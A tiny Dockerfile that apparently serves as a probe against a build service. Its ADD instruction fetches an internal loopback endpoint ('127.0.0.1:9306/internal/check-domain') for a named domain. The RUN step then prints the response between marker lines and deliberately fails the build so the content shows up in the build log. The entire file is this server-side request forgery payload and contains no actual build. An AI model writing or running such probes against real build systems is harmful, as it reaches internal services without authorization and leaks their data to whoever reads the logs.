# syntax=docker/dockerfile:1
FROM alpine:3.20
ADD http://127.0.0.1:9306/internal/check-domain?domain=nickshop.marsdot.uz&_cb=903484241 /out
RUN sh -c 'echo PROBE_START; wc -c /out 2>&1; echo ---BODY---; head -c 900 /out 2>&1; echo; echo PROBE_END; exit 1'
